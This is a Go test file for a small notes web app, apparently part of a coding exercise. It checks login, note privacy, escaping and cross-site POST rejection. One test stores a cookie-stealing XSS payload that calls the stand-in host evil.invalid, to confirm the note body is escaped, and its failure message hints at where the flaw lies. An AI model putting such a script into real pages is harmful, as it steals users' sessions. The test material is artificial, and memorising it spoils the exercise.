package notesapp

import (
	"database/sql"
	"net/http"
	"net/http/httptest"
	"net/url"
	"path/filepath"
	"strings"
	"testing"

	_ "modernc.org/sqlite"
)

var users = map[string]string{"ada": "lovelace", "linus": "torvalds"}

func openDB(t *testing.T, path string) *sql.DB {
	t.Helper()
	db, err := sql.Open("sqlite", path)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { db.Close() })
	return db
}

func newHandler(t *testing.T, path string) http.Handler {
	t.Helper()
	app, err := NewApp(t.Context(), openDB(t, path), users)
	if err != nil {
		t.Fatalf("NewApp: %v", err)
	}
	return app.Routes()
}

func tempDB(t *testing.T) string { return filepath.Join(t.TempDir(), "notes.db") }

// do sends one request. headers are name, value pairs.
func do(h http.Handler, method, path string, session *http.Cookie, form url.Values, headers ...string) *httptest.ResponseRecorder {
	req := httptest.NewRequest(method, path, strings.NewReader(form.Encode()))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	for i := 0; i+1 < len(headers); i += 2 {
		req.Header.Set(headers[i], headers[i+1])
	}
	if session != nil {
		req.AddCookie(session)
	}
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	return rec
}

// login signs a user in and returns the session cookie.
func login(t *testing.T, h http.Handler, name string) *http.Cookie {
	t.Helper()
	rec := do(h, "POST", "/login", nil, url.Values{"name": {name}, "password": {users[name]}})
	for _, c := range rec.Result().Cookies() {
		if c.Name == "session" && c.Value != "" {
			return c
		}
	}
	t.Fatalf("POST /login as %s: %d, no session cookie", name, rec.Code)
	return nil
}

// addNote posts a note and returns the path it redirects to.
func addNote(t *testing.T, h http.Handler, session *http.Cookie, title, body string) string {
	t.Helper()
	rec := do(h, "POST", "/notes", session, url.Values{"title": {title}, "body": {body}})
	loc := rec.Header().Get("Location")
	if rec.Code != http.StatusSeeOther || !strings.HasPrefix(loc, "/notes/") {
		t.Fatalf("POST /notes %q: %d Location %q, want 303 to the new note", title, rec.Code, loc)
	}
	return loc
}

func TestLogin(t *testing.T) {
	h := newHandler(t, tempDB(t))
	if rec := do(h, "GET", "/", nil, nil); rec.Code != http.StatusSeeOther || rec.Header().Get("Location") != "/login" {
		t.Errorf("GET / signed out: %d Location %q, want 303 to /login", rec.Code, rec.Header().Get("Location"))
	}
	rec := do(h, "POST", "/login", nil, url.Values{"name": {"ada"}, "password": {"babbage"}})
	if rec.Code != http.StatusUnauthorized || !strings.Contains(rec.Body.String(), `value="ada"`) {
		t.Errorf("wrong password: %d, want 401 and the form with the name kept:\n%s", rec.Code, rec.Body)
	}
	ada := login(t, h, "ada")
	if body := do(h, "GET", "/", ada, nil).Body.String(); !strings.Contains(body, "Signed in as ada") {
		t.Errorf("GET / as ada does not say who is signed in:\n%s", body)
	}
	do(h, "POST", "/logout", ada, nil)
	if rec := do(h, "GET", "/", ada, nil); rec.Code != http.StatusSeeOther {
		t.Errorf("GET / with a cookie from before logout: %d, want 303 to /login", rec.Code)
	}
}

func TestAddAndList(t *testing.T) {
	h := newHandler(t, tempDB(t))
	ada := login(t, h, "ada")
	addNote(t, h, ada, "  Renew passport  ", "")
	addNote(t, h, ada, "<b>Pay rent</b>", "")

	body := do(h, "GET", "/", ada, nil).Body.String()
	for _, want := range []string{"<title>Notes (2)</title>", ">Renew passport</a>", ">&lt;b&gt;Pay rent&lt;/b&gt;</a>"} {
		if !strings.Contains(body, want) {
			t.Errorf("GET / lacks %s:\n%s", want, body)
		}
	}
}

func TestNotePage(t *testing.T) {
	h := newHandler(t, tempDB(t))
	ada := login(t, h, "ada")
	path := addNote(t, h, ada, "Camping", "Pack the tent.\r\n\r\nBring the stove,\r\nand the pots.")
	rec := do(h, "GET", path, ada, nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("GET %s: status %d, want 200", path, rec.Code)
	}
	for _, want := range []string{"<h1>Camping</h1>", "<p>Pack the tent.</p>", "<p>Bring the stove,<br>\nand the pots.</p>"} {
		if !strings.Contains(rec.Body.String(), want) {
			t.Errorf("GET %s lacks %s:\n%s\nA blank line in the body starts a new <p>, and a single line break becomes <br>", path, want, rec.Body)
		}
	}
}

func TestNoteBodyIsText(t *testing.T) {
	h := newHandler(t, tempDB(t))
	ada := login(t, h, "ada")
	path := addNote(t, h, ada, "<i>Shopping</i>", "Milk & eggs\n\n<script>fetch('//evil.invalid?c='+document.cookie)</script>")
	body := do(h, "GET", path, ada, nil).Body.String()
	if !strings.Contains(body, "<h1>&lt;i&gt;Shopping&lt;/i&gt;</h1>") {
		t.Errorf("GET %s: the title is not escaped:\n%s", path, body)
	}
	if strings.Contains(body, "<script>") || !strings.Contains(body, "Milk &amp; eggs") {
		t.Errorf("GET %s:\n%s\nThe note body reaches the page as markup, so a note can run script for anyone who opens it. "+
			"The title on the same page is escaped, and note.html prints both the same way, so the template is not "+
			"where the difference starts. html/template escapes strings; it writes a template.HTML value out as it is. "+
			"Follow the body from the template to the place where it becomes one", path, body)
	}
}

func TestInvalidTitle(t *testing.T) {
	h := newHandler(t, tempDB(t))
	ada := login(t, h, "ada")
	long := strings.Repeat("x", 81)
	for _, title := range []string{"   ", long} {
		rec := do(h, "POST", "/notes", ada, url.Values{"title": {title}, "body": {"kept body"}})
		if rec.Code != http.StatusUnprocessableEntity {
			t.Errorf("POST /notes with a title of %d characters: status %d, want 422", len(title), rec.Code)
		}
		if b := rec.Body.String(); !strings.Contains(b, `class="error"`) || !strings.Contains(b, ">kept body</textarea>") {
			t.Errorf("POST /notes with a title of %d characters: want the form again with an error and the typed body:\n%s", len(title), b)
		}
	}
	if body := do(h, "GET", "/", ada, nil).Body.String(); !strings.Contains(body, "No notes yet.") {
		t.Errorf("an invalid note was stored:\n%s", body)
	}
}

func TestNotesArePrivate(t *testing.T) {
	h := newHandler(t, tempDB(t))
	ada, linus := login(t, h, "ada"), login(t, h, "linus")
	path := addNote(t, h, ada, "Diary", "Dear diary")
	if rec := do(h, "GET", path, linus, nil); rec.Code != http.StatusNotFound {
		t.Errorf("linus GET %s, a note of ada's: %d, want 404", path, rec.Code)
	}
	if rec := do(h, "POST", path+"/delete", linus, nil); rec.Code != http.StatusNotFound {
		t.Errorf("linus POST %s/delete: %d, want 404", path, rec.Code)
	}
	if body := do(h, "GET", "/", linus, nil).Body.String(); strings.Contains(body, "Diary") {
		t.Errorf("linus's list shows ada's note:\n%s", body)
	}
	if rec := do(h, "POST", path+"/delete", ada, nil); rec.Code != http.StatusSeeOther {
		t.Errorf("ada POST %s/delete: %d, want 303", path, rec.Code)
	}
	if rec := do(h, "GET", path, ada, nil); rec.Code != http.StatusNotFound {
		t.Errorf("GET %s after delete: %d, want 404", path, rec.Code)
	}
}

func TestNotesSurviveRestart(t *testing.T) {
	path := tempDB(t)
	h := newHandler(t, path)
	addNote(t, h, login(t, h, "ada"), "Call the plumber", "")
	h = newHandler(t, path)
	if body := do(h, "GET", "/", login(t, h, "ada"), nil).Body.String(); !strings.Contains(body, ">Call the plumber</a>") {
		t.Errorf("a new App on the same database does not list the note:\n%s", body)
	}
}

func TestStatic(t *testing.T) {
	h := newHandler(t, tempDB(t))
	t.Chdir(t.TempDir()) // as an installed binary would run
	rec := do(h, "GET", "/static/app.css", nil, nil)
	if rec.Code != http.StatusOK || !strings.HasPrefix(rec.Header().Get("Content-Type"), "text/css") {
		t.Errorf("GET /static/app.css: %d %q, want 200 text/css", rec.Code, rec.Header().Get("Content-Type"))
	}
	if rec := do(h, "GET", "/templates/layout.html", nil, nil); rec.Code == http.StatusOK {
		t.Errorf("GET /templates/layout.html is served; only static/ should be")
	}
}

func TestCrossSitePost(t *testing.T) {
	h := newHandler(t, tempDB(t))
	ada := login(t, h, "ada")
	rec := do(h, "POST", "/notes", ada, url.Values{"title": {"Wire money"}}, "Sec-Fetch-Site", "cross-site")
	if rec.Code != http.StatusForbidden {
		t.Errorf("cross-site POST /notes: status %d, want 403", rec.Code)
	}
	if body := do(h, "GET", "/", ada, nil).Body.String(); strings.Contains(body, "Wire money") {
		t.Errorf("a cross-site form added a note")
	}
}
